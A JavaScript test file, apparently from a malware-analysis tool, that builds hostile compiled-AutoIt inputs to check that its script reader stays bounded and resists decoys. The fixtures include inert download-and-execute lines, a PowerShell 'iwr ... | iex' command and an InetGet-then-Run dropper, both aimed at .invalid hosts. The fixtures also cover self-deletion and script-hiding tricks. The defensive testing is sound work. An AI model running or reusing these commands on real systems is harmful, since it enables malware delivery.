'use strict';
// ════════════════════════════════════════════════════════════════════════════
// autoit-hostile.test.js — compiled AutoIt script data built to make the
// reader (src/renderers/autoit-script.js) hang, grow, stay silent, or show
// text the program does not run. The reader runs on the page's thread,
// where no timer can stop it, so each case is held to a time well under a
// second's work per megabyte, and to saying what it did not read. Every
// case is generated here, inert (`.invalid` hosts); none is a real
// program's bytes.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'src/constants.js',
  'src/util/bytes.js',
  'src/inner-files.js',
  'src/renderers/autoit-script.js',
], { expose: ['AutoItScript', 'InnerFiles', 'PARSER_LIMITS', 'IOC'] });
const { AutoItScript: A, PARSER_LIMITS: L, InnerFiles } = ctx;
const B = require('../helpers/autoit-builder.js')(A);
const findings = () => ({ risk: 'low', externalRefs: [], interestingStrings: [], metadata: {} });
const text = (d) => new TextDecoder().decode(d);
const a3x = (entries, o) => B.script('EA06', entries, o);
const run = (d, host) => A.analyse(d, host || { format: 'a3x' });
const timed = (fn) => { const t0 = Date.now(); const out = fn(); return [out, Date.now() - t0]; };
const MAX = InnerFiles.maxBytes();
const num = (v) => { const b = new Uint8Array(5); b[0] = 0x05; new DataView(b.buffer).setInt32(1, v, true); return { raw: b }; };
const dbl = (v) => { const b = new Uint8Array(9); b[0] = 0x20; new DataView(b.buffer).setFloat64(1, v, true); return { raw: b }; };
// A script entry whose tokens unpack from `prefix` and `n` bytes repeating
// its last `dist` bytes.
const filled = (prefix, n, dist, tail) => {
  const stored = B.fill('EA06', prefix, n, { dist, tail });
  return B.entry('EA06', { stored, data: new Uint8Array(1), size: prefix.length + n + (tail ? tail.length : 0) });
};
// A stand-in PE host: SCRIPT resource leaves, the overlay, a signature.
const peHost = (b, o) => {
  const opt = o || {};
  return {
    format: 'pe', overlayStart: opt.overlay === undefined ? b.length : opt.overlay,
    pe: {
      resources: { leaves: (opt.leaves || []).map(x => ({ typeId: x.type || 10, nameStr: x.name || 'SCRIPT', fileOffset: x.at, size: x.size })) },
      dataDirectories: [{}, {}, {}, {}, opt.cert ? { rva: opt.cert[0], size: opt.cert[1] } : { rva: 0, size: 0 }],
    },
  };
};
const RUN_EVIL = [{ fn: 'Run' }, { op: '(' }, { s: 'powershell -c iwr http://payload.example.invalid/a.ps1|iex' }, { op: ')' }];
const HELLO = [{ fn: 'MsgBox' }, { op: '(' }, { n: 0 }, { op: ',' }, { s: 'hello' }, { op: ')' }];

// ── Time and memory ─────────────────────────────────────────────────────────

test('2,000 built-in names, then one repeated millions of times: the count is a counter', () => {
  const parts = [B.u32(1)];
  for (let i = 0; i < 2000; i++) parts.push(B.name(0x31, 'F' + i));
  const rep = B.name(0x31, 'QQ');
  parts.push(rep);
  const prefix = B.concat(parts);
  const n = Math.floor((24 * 1024 * 1024) / rep.length) * rep.length;
  const d = a3x([filled(prefix, n, rep.length)]);
  assert.ok(d.length < 200 * 1024);
  const [m, ms] = timed(() => run(d));
  assert.ok(ms < 5000, 'took ' + ms + ' ms');
  assert.equal(m.calls.length, L.AUTOIT_MAX_LISTED);
  assert.ok(!m.calls.some(([k]) => k === 'QQ'));
});

test('the search for entries without a header: markers tried and bytes decrypted are capped, and the cap is said', () => {
  // One million "FILE" markers, each claiming a 4,096-character name.
  const unit = B.concat([A.FILE_ENC.EA06, B.u32(4096 ^ A.GEN.EA06.nameLen)]);
  const fill = new Uint8Array(1_000_000 * unit.length);
  for (let i = 0; i < 1_000_000; i++) fill.set(unit, i * unit.length);
  const d = B.stub(fill);
  const [m, ms] = timed(() => run(d, { format: 'pe' }));
  assert.ok(ms < 5000, 'took ' + ms + ' ms');
  assert.match(m.problems[0], /compiled-script stub, but no compiled script was found/);
  assert.match(m.problems[0], /stopped after 65,536 places, its cap/);
  // Markers whose names do read: the keystream spent on them is capped.
  const named = B.entry('EA06', { name: 'x'.repeat(4000), path: 'y'.repeat(4000), data: B.ascii('z'), storedSize: 0x7FFFFFF0 });
  const many = [];
  for (let i = 0; i < 3000; i++) many.push(named);
  const [m2, ms2] = timed(() => run(B.stub(B.concat(many)), { format: 'pe' }));
  assert.ok(ms2 < 5000, 'took ' + ms2 + ' ms');
  assert.ok(m2);
});

test('indentation and empty lines are charged: 32 Func lines then millions of empty ones', () => {
  for (const depth of [0, 2, 32]) {
    const pre = [B.u32(0xFFFFFFFF)];
    for (let i = 0; i < depth; i++) pre.push(B.name(0x30, 'Func'), Uint8Array.of(0x7F));
    pre.push(Uint8Array.of(0x7F));
    const prefix = B.concat(pre);
    const d = a3x([filled(prefix, 32 * 1024 * 1024 - prefix.length - 64, 1)]);
    const before = process.memoryUsage().heapUsed;
    const [m, ms] = timed(() => run(d));
    const grew = process.memoryUsage().heapUsed - before;
    assert.ok(ms < 5000, 'depth ' + depth + ' took ' + ms + ' ms');
    assert.ok(m.script.chars <= MAX, 'chars ' + m.script.chars);
    assert.ok(grew < 400 * 1024 * 1024, 'heap grew ' + grew);
    assert.ok(m.script.limits.length, 'the cap is said');
  }
});

test('millions of one-token lines: capped by lines and characters, said', () => {
  const unit = Uint8Array.of(0x41, 0x7F);
  const prefix = B.concat([B.u32(0xFFFFFFFF), unit]);
  const d = a3x([filled(prefix, 32 * 1024 * 1024 - 64, unit.length)]);
  const [m, ms] = timed(() => run(d));
  assert.ok(ms < 5000, 'took ' + ms + ' ms');
  assert.equal(m.script.lines, L.AUTOIT_MAX_LINES);
  assert.match(m.script.limits.join(' '), /written to 4,000,000 lines/);
});

test('entries past the cap are not read', () => {
  const g = A.GEN.EA05;
  const e = B.concat([A.FILE_ENC.EA05, B.u32(0 ^ g.nameLen), B.u32(0 ^ g.pathLen), Uint8Array.of(0), B.u32(0 ^ g.size), B.u32(0 ^ g.size), B.u32(1 ^ g.crc), new Uint8Array(16)]);
  const head = B.concat([Uint8Array.from(A.SIG), B.ascii('AU3!EA05'), new Uint8Array(16)]);
  const n = 300_000;
  const d = new Uint8Array(head.length + n * e.length);
  d.set(head);
  for (let i = 0; i < n; i++) d.set(e, head.length + i * e.length);
  const [m, ms] = timed(() => run(d));
  assert.ok(ms < 3000, 'took ' + ms + ' ms');
  assert.equal(m.entries.length, L.AUTOIT_MAX_ENTRIES);
  assert.match(m.limits.join(' '), /more than 10,000 entries; the ones after the first 10,000 were not read/);
});

// ── Silence ─────────────────────────────────────────────────────────────────

test('a decoy does not hide the script in the SCRIPT resource', () => {
  const real = a3x([B.entry('EA06', { data: B.tokens([RUN_EVIL]) })]);
  real.set(B.ascii('XU3!XXXX'), 16);
  const decoy = a3x([B.entry('EA06', { data: B.tokens([HELLO]) })]);
  const head = B.stub(null);
  const d = B.concat([head, real, decoy]);
  const host = peHost(d, { leaves: [{ at: head.length, size: real.length }], overlay: head.length + real.length });
  const m = run(d, host);
  assert.equal(m.where.label, 'resource RCDATA / SCRIPT');
  assert.match(m.script.text, /payload\.example\.invalid/);
  // Both read, both members; two scripts are said.
  assert.equal(m.scripts.length, 2);
  assert.equal(m.scriptCount, 2);
  assert.match(m.scripts[1].text, /hello/);
  // The SCRIPT resource rekeyed (unreadable), the decoy standard: the
  // decoy is read and the resource is said not to be.
  const rekeyed = a3x([B.entry('EA06', { data: B.tokens([RUN_EVIL]), fileKey: 0x1234 })]);
  const d2 = B.concat([head, rekeyed, decoy]);
  const m2 = run(d2, peHost(d2, { leaves: [{ at: head.length, size: rekeyed.length }], overlay: head.length + rekeyed.length }));
  assert.match(m2.problems.join(' '), /the SCRIPT resource \(RCDATA, [\d,]+ bytes at byte [\d,]+\), where the stub reads its script, was not read as a compiled script/);
  const f = findings();
  A.apply(f, d2, peHost(d2, { leaves: [{ at: head.length, size: rekeyed.length }], overlay: head.length + rekeyed.length }));
  assert.equal(f.incomplete[0].severity, 'medium');
});

// Every place a script can sit is accounted for: the bytes of the SCRIPT
// resources, an interpreter's overlay and a bare .a3x that no list read are
// searched, and what stays unexplained is said. A decoy that reads cannot
// hide the script beside it.
const DROPPER = [
  [{ fn: 'InetGet' }, { op: '(' }, { s: 'http://payload.example.invalid/a.exe' }, { op: ',' }, { mac: 'TempDir' }, { op: '&' }, { s: '\\a.exe' }, { op: ')' }],
  [{ fn: 'Run' }, { op: '(' }, { mac: 'TempDir' }, { op: '&' }, { s: '\\a.exe' }, { op: ')' }],
];
// The real script, its magic changed (start and end) or its entries
// written with another key; a standard decoy.
const evilMagic = () => { const x = a3x([B.entry('EA06', { data: B.tokens(DROPPER) })]); x.set(B.ascii('XU3!'), 16); x.set(B.ascii('XU3!'), x.length - 8); return x; };
const evilKey = () => { const x = a3x([B.entry('EA06', { data: B.tokens(DROPPER), fileKey: 0x1234 })]); x.set(B.ascii('XU3!'), 16); x.set(B.ascii('XU3!'), x.length - 8); return x; };
const decoyOf = () => a3x([B.entry('EA06', { data: B.tokens([HELLO]) })]);
const pad = (n) => new Uint8Array(n);
const realRead = (m) => m.scripts.some(sc => /payload\.example\.invalid/.test(sc.text));
const unreadRow = (m) => /bytes of .* were not read as compiled script data|was not read as a compiled script/.test(m.problems.join(' '));

test('a decoy in the bare .a3x: the real script before it, its magic changed, is read', () => {
  // The header says the script starts at byte 0; a decoy that reads
  // follows it.
  const d = B.concat([evilMagic(), decoyOf()]);
  assert.equal(A.a3xHeader(d).at, 0);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  assert.ok(realRead(m));
  assert.equal(m.scriptCount, 2);
  assert.match(text(f._innerFiles[0].read()), /payload\.example\.invalid/);
  assert.ok(f.externalRefs.some(r => r.url === 'Compiled AutoIt data holds more than one script'));
  // Its entries written with another key: not readable, and said.
  const d2 = B.concat([evilKey(), decoyOf()]);
  const g = findings();
  const m2 = A.apply(g, d2, { format: 'a3x' });
  assert.ok(!realRead(m2));
  assert.match(m2.problems.join(' '), /^[\d,]+ bytes of the file were not read as compiled script data \(at byte 0\)/);
  assert.equal(g.incomplete[0].severity, 'medium');
});

test('decoys in a program: every place the stub can read is accounted for', () => {
  const head = B.stub(null);
  // In the SCRIPT resource: the real script (magic changed), then the
  // decoy, then padding; the decoy first, the real one after.
  for (const order of ['real-first', 'decoy-first']) {
    const parts = order === 'real-first' ? [evilMagic(), decoyOf()] : [decoyOf(), evilMagic()];
    const leaf = B.concat([...parts, pad(4000)]);
    const d = B.concat([head, leaf]);
    const m = run(d, peHost(d, { leaves: [{ at: head.length, size: leaf.length }] }));
    assert.ok(realRead(m), order);
    assert.equal(m.scriptCount, 2, order);
    assert.ok(!unreadRow(m), order);
  }
  // The real one rekeyed (unreadable) before the decoy: its bytes said.
  {
    const leaf = B.concat([evilKey(), decoyOf(), pad(4000)]);
    const d = B.concat([head, leaf]);
    const f = findings();
    const m = A.apply(f, d, peHost(d, { leaves: [{ at: head.length, size: leaf.length }] }));
    assert.match(m.problems.join(' '), /[\d,]+ bytes of the SCRIPT resource \(RCDATA, [\d,]+ bytes at byte [\d,]+\), where the stub reads its script, were not read as compiled script data/);
    assert.equal(f.incomplete[0].severity, 'medium');
  }
  // The decoy in the resource, the real script without a header in the
  // overlay.
  {
    const leaf = decoyOf();
    const d = B.concat([head, leaf, evilMagic()]);
    const m = run(d, peHost(d, { leaves: [{ at: head.length, size: leaf.length }], overlay: head.length + leaf.length }));
    assert.ok(realRead(m));
    assert.equal(m.scriptCount, 2);
  }
  // An interpreter (no SCRIPT resource) whose overlay holds the real
  // script, then a decoy.
  {
    const d = B.concat([head, evilMagic(), decoyOf()]);
    const m = run(d, peHost(d, { overlay: head.length }));
    assert.ok(realRead(m));
  }
  // An ICON named SCRIPT holding the decoy; the real script in RCDATA /
  // SCRIPT: the RCDATA one is the stub's, and it is read.
  {
    const icon = decoyOf(), rc = B.concat([evilMagic(), pad(100)]);
    const d = B.concat([head, icon, rc]);
    const m = run(d, peHost(d, { leaves: [{ at: head.length, size: icon.length, type: 3 }, { at: head.length + icon.length, size: rc.length }] }));
    assert.ok(realRead(m));
    assert.match(m.where.label, /RCDATA/);
    assert.match(m.script.text, /payload\.example\.invalid/);
  }
  // A signature entry pointing at the script data (not a certificate):
  // those bytes stay in the overlay and are read.
  {
    const ov = B.concat([B.u32(64), Uint8Array.of(0, 2, 2, 0), pad(56), evilMagic(), decoyOf()]);
    const d = B.concat([head, ov]);
    const m = run(d, peHost(d, { overlay: head.length, cert: [head.length + 64, ov.length - 64] }));
    assert.ok(realRead(m));
  }
});

test('a script hidden in a decoy\'s carried file is found; thousands of resources named SCRIPT are capped', () => {
  // The decoy's carried file is the real script's bytes (its magic
  // changed): every byte of the place is covered by the decoy, yet the
  // entries inside are found and read.
  const head = B.stub(null);
  const hidden = evilMagic();
  // (Stored so that, as the file holds it, the carried file's bytes are
  // the hidden list: the keystream is an XOR.)
  const stored = B.crypt(hidden, A.GEN.EA06.data, 'EA06');
  const leaf = a3x([B.entry('EA06', { data: B.tokens([HELLO]) }), B.entry('EA06', { name: 'blob.bin', stored, compressed: false, data: stored })]);
  assert.ok(B.concat([leaf]).join(',').includes(hidden.subarray(40, 60).join(',')));
  const d = B.concat([head, leaf]);
  const m = run(d, peHost(d, { leaves: [{ at: head.length, size: leaf.length }] }));
  assert.ok(realRead(m));
  assert.equal(m.scriptCount, 2);
  // 10,000 leaves named SCRIPT, each a copy of one decoy: bounded, said.
  const one = decoyOf();
  const many = [];
  for (let i = 0; i < 10_000; i++) many.push({ at: head.length, size: one.length });
  const d2 = B.concat([head, one]);
  const [m2, ms] = timed(() => run(d2, peHost(d2, { leaves: many })));
  assert.ok(ms < 2000, ms + ' ms');
  assert.match(m2.limits.join(' '), /10,000 resources are named SCRIPT; the first 16 were accounted for/);
});

test('padding, a signature and the trailer are not unread bytes; one script is not said twice', () => {
  const head = B.stub(null);
  const one = a3x([B.entry('EA06', { data: B.tokens(DROPPER) })]);
  const leaf = B.concat([one, pad(3000)]);
  const cert = B.concat([B.u32(512), Uint8Array.of(0, 2, 2, 0), pad(504)]);
  const d = B.concat([head, leaf, pad(16), cert]);
  const f = findings();
  const m = A.apply(f, d, peHost(d, { leaves: [{ at: head.length, size: leaf.length }], overlay: head.length + leaf.length, cert: [d.length - 512, 512] }));
  assert.equal(m.problems.length, 0, m.problems.join(" "));
  assert.equal(m.scriptCount, undefined);
  assert.equal(f.incomplete, undefined);
  // An interpreter whose overlay is its script data alone.
  const d2 = B.concat([head, one]);
  const m2 = run(d2, peHost(d2, { overlay: head.length }));
  assert.equal(m2.problems.length, 0, m2.problems.join(" "));
});

test('the search without a header: one budget for both generations, in file order, its cap said', () => {
  // An EA05 script (magic changed) first, then more EA06 markers than the
  // search tries.
  const evil = B.script('EA05', [B.entry('EA05', { data: B.ascii('InetGet("http://payload.example.invalid/a.exe", @TempDir & "\\a.exe")\r\nRun(@TempDir & "\\a.exe")\r\n') })]);
  evil.set(B.ascii('XU3!'), 16);
  const n = L.AUTOIT_MAX_PROBES + 4464;
  const flood = new Uint8Array(n * 4);
  for (let i = 0; i < n; i++) flood.set(A.FILE_ENC.EA06, i * 4);
  const d = B.concat([evil, flood]);
  const [m, ms] = timed(() => run(d));
  assert.ok(ms < 3000, ms + ' ms');
  assert.match(m.script.text, /payload\.example\.invalid/);
  assert.match(m.problems.join(' '), /bytes of the file were not read as compiled script data .*\(the search for entries whose header was changed stopped after 65,536 places, its cap\)/);
  // Nothing found at all: the cap's reason is kept.
  const d2 = B.concat([Uint8Array.from(A.SIG), B.ascii('XU3!EA05'), pad(16), flood]);
  const f = findings();
  A.apply(f, d2, { format: 'a3x' });
  assert.match(f.incomplete[0].why, /no entry of it reads .*stopped after 65,536 places, its cap/);
});

test('"no script inside" needs positive evidence', () => {
  const rekeyed = a3x([B.entry('EA06', { data: B.tokens([RUN_EVIL]), fileKey: 0x1234 })]);
  // Stub strings patched (only the interpreter's key left), a SCRIPT
  // resource that does not read: incomplete, not "no script inside".
  const head = B.stub(null, { strings: 'nothing to see' });
  const d = B.concat([head, rekeyed]);
  const f = findings();
  const m = A.apply(f, d, peHost(d, { leaves: [{ at: head.length, size: rekeyed.length }], overlay: d.length }));
  assert.ok(!m.interpreterOnly);
  assert.match(m.problems[0], /the AutoIt v3 interpreter with the SCRIPT resource .* which starts with the compiled-AutoIt signature, that does not read as a compiled script/);
  assert.equal(f.incomplete[0].severity, 'medium');
  // An overlay that does not read, no SCRIPT resource.
  const g = findings();
  const m2 = A.apply(g, d, peHost(d, { overlay: head.length }));
  assert.match(m2.problems[0], /the AutoIt v3 interpreter with the overlay \([\d,]+ bytes appended at byte [\d,]+\) that does not read/);
  // An overlay that is only the signature and zeros: the bare interpreter.
  // (A WIN_CERTIFICATE: its length, revision 2, type 2.)
  const bare = B.concat([head, new Uint8Array(64), B.u32(400), Uint8Array.of(0, 2, 2, 0), B.ascii('CERT'.repeat(98))]);
  const h = findings();
  const m3 = A.apply(h, bare, peHost(bare, { overlay: head.length, cert: [head.length + 64, 400] }));
  assert.ok(m3.interpreterOnly);
  assert.equal(h.incomplete, undefined);
  // No stub strings at all, the magic changed: the SCRIPT resource is
  // searched and read.
  const changed = a3x([B.entry('EA06', { data: B.tokens([RUN_EVIL]) })]);
  changed.set(B.ascii('XU3!XXXX'), 16);
  const plain = B.concat([B.stub(null, { plain: true }), changed]);
  const at = plain.length - changed.length;
  const m4 = run(plain, peHost(plain, { leaves: [{ at, size: changed.length }] }));
  assert.match(m4.script.text, /payload\.example\.invalid/);
  assert.match(m4.notes.join(' '), /magic was changed/);
});

test('a carried file larger than the contents scan reads, its size field lying: said, listed at its size', () => {
  const big = new Uint8Array(MAX + 4096).fill(0x20);
  big.set(B.ascii('Invoke-WebRequest http://tail.example.invalid/x'), big.length - 60);
  const d = a3x([B.entry('EA06', { data: B.tokens([HELLO]) }), B.entry('EA06', { name: 'p.ps1', path: 'C:\\p.ps1', data: big, compressed: false, size: 100 })]);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  assert.match(m.limits.join(' '), /1 carried file unpack to more than 33,554,432 bytes \(p\.ps1: 33,558,528\)/);
  assert.match(m.notes.join(' '), /says 100, is 33,558,528/);
  const member = f._innerFiles.find(e => e.path === 'p.ps1');
  assert.equal(member.size, MAX + 4096);
  assert.ok(f.incomplete.some(x => x.severity === 'info'));
});

test('a carried file whose compressed data ends early or points before its start: said, what it gives analysed', () => {
  const short = B.stream('EA06', 1000, (put) => { for (const x of B.ascii('hello')) { put(1, 1); put(x, 8); } });
  const back = B.stream('EA06', 1000, (put) => { for (const x of B.ascii('hello')) { put(1, 1); put(x, 8); } put(0, 1); put(500, 15); put(0, 2); });
  const d = a3x([B.entry('EA06', { data: B.tokens([HELLO]) }),
    B.entry('EA06', { name: 'short.txt', stored: short, data: new Uint8Array(1000) }),
    B.entry('EA06', { name: 'back.txt', stored: back, data: new Uint8Array(1000) })]);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  assert.match(m.problems.join(' '), /2 carried files do not unpack in full \(short\.txt, back\.txt: the compressed data ends after 5 of the 1,000 bytes/);
  assert.equal(f.incomplete[0].severity, 'medium');
  const members = f._innerFiles;
  assert.equal(text(members.find(e => e.path === 'short.txt').read()), 'hello');
});

test('a carried file named script.au3, listed first, does not take the script\'s place', () => {
  const ents = [B.entry('EA06', { name: 'script.au3', path: 'C:\\b\\script.au3', data: B.ascii('MsgBox(0, "hello")\r\n') }), B.entry('EA06', { data: B.tokens([RUN_EVIL]) })];
  for (let i = 0; i < 300; i++) ents.push(B.entry('EA06', { name: 'm' + i + '.js', path: 'C:\\b\\m' + i + '.js', data: B.ascii('var a' + i + ' = 1;\n') }));
  const d = a3x(ents);
  const m = run(d);
  const members = A.innerFiles(m, d);
  assert.equal(members[0].path, 'script.au3');
  assert.equal(members[0].scriptKind, 'au3');
  assert.match(text(members[0].read()), /payload\.example\.invalid/);
  assert.ok(members.some(e => e.path === 'carried/script.au3' && !e.scriptKind));
});

test('two script entries: each is analysed as its own text', () => {
  const d = a3x([B.entry('EA06', { data: B.tokens([HELLO]) }), B.entry('EA06', { name: '>AUTOIT SCRIPT<', data: B.tokens([RUN_EVIL]) })]);
  const m = run(d);
  const members = A.innerFiles(m, d);
  assert.deepEqual(members.map(e => e.path).join(' '), 'script.au3 script-2.au3');
  assert.match(text(members[0].read()), /hello/);
  assert.match(text(members[1].read()), /payload\.example\.invalid/);
  assert.equal(m.scriptCount, 2);
  const f = findings();
  A.apply(f, d, { format: 'a3x' });
  assert.ok(f.externalRefs.some(r => r.url === 'Compiled AutoIt data holds more than one script' && r.severity === 'medium'));
});

test('script text past the contents scan\'s limit: its head is analysed, the cut said', () => {
  // Line 1 downloads; then one line of numbers past 32 Mi characters.
  const line1 = B.tokens([[{ fn: 'InetGet' }, { op: '(' }, { s: 'http://payload.example.invalid/stage2.exe' }, { op: ',' }, { s: 'C:\\Users\\Public\\s.exe' }, { op: ')' }]], 2);
  const unit = B.concat([num(-2147483648).raw, Uint8Array.of(0x40)]);
  const prefix = B.concat([line1, B.name(0x33, 'a'), Uint8Array.of(0x41), unit]);
  const d = a3x([filled(prefix, 6 * 3_000_000, 6, Uint8Array.of(0x7F))]);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  assert.ok(m.script.chars <= MAX);
  const member = f._innerFiles[0];
  const bytes = member.read();
  assert.ok(bytes.length <= MAX);
  assert.match(text(bytes.subarray(0, 200)), /^InetGet\("http:\/\/payload\.example\.invalid\/stage2\.exe"/);
  assert.match(m.script.limits.join(' '), /written to 33,554,432 characters/);
  // Characters that take more than a byte in UTF-8: the member is cut to
  // whole lines under the limit, and that is said.
  // (€ is two bytes as a token, three in UTF-8.)
  const wide = B.tokens([[{ s: '€'.repeat(30000) }]]);
  const lines = [];
  for (let i = 0; i < 400; i++) lines.push(wide);
  const d2 = a3x([B.entry('EA06', { data: B.concat([B.u32(400), ...lines.map(x => x.subarray(4))]) })]);
  const g = findings();
  const m2 = A.apply(g, d2, { format: 'a3x' });
  assert.match(m2.script.limits.join(' '), /bytes as UTF-8; the first 33,554,432 \(whole lines\) are analysed/);
  const b2 = g._innerFiles[0].read();
  assert.ok(b2.length <= MAX && b2[b2.length - 1] === 0x0A);
});

test('a line count smaller than the lines present: the rest shown as comments and said', () => {
  const d = a3x([B.entry('EA06', { data: B.tokens([HELLO, RUN_EVIL], 1) })]);
  const m = run(d);
  assert.equal(m.script.text, 'MsgBox(0, "hello")\n; [Loupe] the script declares 1 line; the data after them follows, as comments\n; Run("powershell -c iwr http://payload.example.invalid/a.ps1|iex")\n');
  assert.equal(m.script.lines, 1);
  assert.match(m.script.problems[0], /data follows the 1 line the script declares \(1 more line of tokens/);
});

test('.a3x detection: a changed signature, a changed magic, bytes before the header', () => {
  const s = B.tokens([RUN_EVIL]);
  const sig = a3x([B.entry('EA06', { data: s })], { sig: new Uint8Array(16).fill(0x41) });
  assert.deepEqual({ ...A.a3xHeader(sig) }, { at: 0, gen: 'EA06', sig: 'changed', magic: 'standard' });
  const magic = a3x([B.entry('EA06', { data: s })], { subtype: 'XX99' });
  assert.deepEqual({ ...A.a3xHeader(magic) }, { at: 0, gen: 'EA06', sig: 'standard', magic: 'changed' });
  const prefixed = B.concat([Uint8Array.of(0x0A), a3x([B.entry('EA06', { data: s })])]);
  assert.equal(A.a3xHeader(prefixed).at, 1);
  const m = run(prefixed);
  assert.match(m.script.text, /payload\.example\.invalid/);
  assert.match(m.notes.join(' '), /starts with 1 bytes before the script's header/);
  const mm = run(magic);
  assert.match(mm.script.text, /payload\.example\.invalid/);
  // Not one: a program, a header past the first 512 bytes.
  assert.ok(!A.isA3x(B.concat([B.ascii('MZ'), new Uint8Array(30), a3x([B.entry('EA06', { data: s })])])));
  assert.ok(!A.isA3x(B.concat([new Uint8Array(600), a3x([B.entry('EA06', { data: s })])])));
});

// ── The text shown is the program's ─────────────────────────────────────────

test('line breaks in strings and names do not make lines; names that are not names are marked and rated', () => {
  const lines = [
    [{ kw: 'Local' }, { v: 'banner' }, { op: '=' }, { s: 'v1.0\r\n#cs   old download code, disabled' }],
    RUN_EVIL,
    [{ kw: 'Local' }, { v: 'footer' }, { op: '=' }, { s: '\r\n#ce\r\nMsgBox(0, \'Setup\', \'Done\')' }],
    [{ kw: 'Local' }, { v: 'A\r\nFileDelete(@ScriptFullPath)\r\n$B' }, { op: '=' }, { n: 1 }],
    [{ v: 'x' }, { op: '=' }, { s: 'a\u2028b\u0000c\u202Ed' }],
    [{ dir: '#cs' }],
    [{ dir: '#include <a.au3>\nRun("calc")' }],
    [{ ufn: 'If' }, { op: '(' }, { op: ')' }],
    [{ v: 'y' }, { op: '=' }, { n: 1 }, { ufn: '_' }],
    [{ kw: 'NotAKeyword' }],
    [{ mac: 'ComSpec & " /c calc"' }],
  ];
  const d = a3x([B.entry('EA06', { data: B.tokens(lines) })]);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  const shown = m.script.text.split('\n');
  assert.equal(shown.length - 1, lines.length);
  assert.equal(m.script.lines, lines.length);
  assert.deepEqual(shown.slice(0, -1), [
    'Local $BANNER = ("v1.0" & @CRLF & "#cs   old download code, disabled")',
    'Run("powershell -c iwr http://payload.example.invalid/a.ps1|iex")',
    'Local $FOOTER = (@CRLF & "#ce" & @CRLF & "MsgBox(0, \'Setup\', \'Done\')")',
    'Local $«A\\u{D}\\u{A}FileDelete(@ScriptFullPath)\\u{D}\\u{A}$B» = 1',
    '$X = ("a" & ChrW(8232) & "b" & ChrW(0) & "c" & ChrW(8238) & "d")',
    '«#cs»',
    '«#include <a.au3>\\u{A}Run("calc")»',
    '«If»()',
    '$Y = 1 «_»',
    '«NotAKeyword»',
    '@«ComSpec & " /c calc"»',
  ].map(x => x.replace('$BANNER', '$banner').replace('$FOOTER', '$footer').replace('$X =', '$x =').replace('$Y =', '$y =')));
  assert.ok(!/[\r\u2028\u2029\u0000\u202E]/.test(m.script.text));
  assert.ok(m.anomalies.length >= 3);
  const row = f.externalRefs.find(r => r.type === ctx.IOC.PATTERN);
  assert.equal(row.severity, 'medium');
  assert.equal(f.risk, 'medium');
});

test('tokens in an order source cannot write are marked, and tokens that would glue are kept apart', () => {
  const lines = [
    [{ dir: '#NoTrayIcon' }, { fn: 'Run' }, { op: '(' }, { s: 'calc' }, { op: ')' }],
    [{ fn: 'Run' }, { op: '(' }, { s: 'calc' }, { op: ')' }, { dir: '#NoTrayIcon' }],
    [{ dir: '#forceref $a _' }],
    [{ v: 'x' }, { op: '=' }, { n: 1 }, { prop: '5' }],
    [{ v: 'x' }, { op: '=' }, { n: 1 }, { prop: 'E5' }],
    [{ v: 'x' }, { op: '=' }, { op: '-' }, { prop: '5' }],
    [{ v: 'x' }, { op: '=' }, { n: 1 }, { n: -1 }],
    [{ v: 'x' }, { op: '=' }, { s: 'a' }, { n: 2 }],
    [{ dir: '#cs-' }],
    [{ dir: '#csX' }],
    [{ dir: '#comments-start' }],
    [{ ufn: '123' }, { op: '(' }, { op: ')' }],
    // What source writes is shown as it is.
    [{ dir: '#NoTrayIcon' }],
    [{ dir: '#forceref $a, $b' }],
    [{ v: 'o' }, { prop: 'Name' }, { op: '=' }, { n: 1 }],
    [{ v: 'x' }, { op: '=' }, { v: 'y' }, { op: '+' }, { n: -1 }],
    [{ v: 'x' }, { op: '=' }, { op: '+' }, { n: -1 }],
    [{ fn: 'Abs' }, { op: '(' }, { op: '+' }, { n: -1 }, { op: ')' }],
  ];
  const d = a3x([B.entry('EA06', { data: B.tokens(lines) })]);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  assert.deepEqual(m.script.text.split('\n').slice(0, -1), [
    '«#NoTrayIcon» Run("calc")',
    'Run("calc") «#NoTrayIcon»',
    '«#forceref $a _»',
    '$x = 1 «.5»',
    '$x = 1 «.E5»',
    '$x = - «.5»',
    '$x = 1 «-1»',
    '$x = "a" «2»',
    '«#cs-»',
    '«#csX»',
    '«#comments-start»',
    '«123»()',
    '#NoTrayIcon',
    '#forceref $a, $b',
    '$o.Name = 1',
    '$x = $y - 1',
    '$x = -1',
    'Abs(-1)',
  ]);
  assert.match(m.anomalies.join(' '), /7 token sequences source cannot write/);
  assert.match(m.anomalies.join(' '), /4 directives source cannot write/);
  assert.match(m.anomalies.join(' '), /1 names source cannot write \(e\.g\. "123"\)/);
  assert.ok(f.externalRefs.some(r => r.url === 'Compiled AutoIt script holds what the compiler does not write' && r.severity === 'medium'));
});

test('strings the text shows as expressions: their values beside the script, for the decoders', () => {
  // A Base64 program wrapped at 76 characters with CRLF in one string.
  const b64 = Buffer.from(B.concat([B.ascii('MZ'), new Uint8Array(58), B.u32(0x80), B.ascii('This program cannot be run in DOS mode.'), new Uint8Array(2000)])).toString('base64');
  const wrapped = b64.match(/.{1,76}/g).join('\r\n');
  const d = a3x([B.entry('EA06', { data: B.tokens([[{ kw: 'Global' }, { v: 'P' }, { op: '=' }, { s: wrapped }], [{ v: 'Q' }, { op: '=' }, { s: 'plain' }]]) })]);
  const f = findings();
  const m = A.apply(f, d, { format: 'a3x' });
  // The script keeps the program's lines; the value is not lost.
  assert.equal(m.script.text.split('\n').length - 1, 2);
  assert.match(m.script.text, /^Global \$P = \("TVo[^"]*" & @CRLF & "/);
  assert.equal(m.script.stringCount, 1);
  const paths = f._innerFiles.map(e => e.path);
  assert.equal(paths.slice(0, 2).join(' '), 'script.au3 strings.txt');
  const st = f._innerFiles[1];
  assert.equal(st.scriptKind, undefined);
  assert.equal(text(st.read()), wrapped + '\n\n');
  // Wrapped Base64 is ordinary data: no anomaly, no row.
  assert.equal(m.anomalies.length, 0);
  assert.equal(f.incomplete, undefined);
  // No such string: no strings member.
  const g = findings();
  A.apply(g, a3x([B.entry('EA06', { data: B.tokens([HELLO]) })]), { format: 'a3x' });
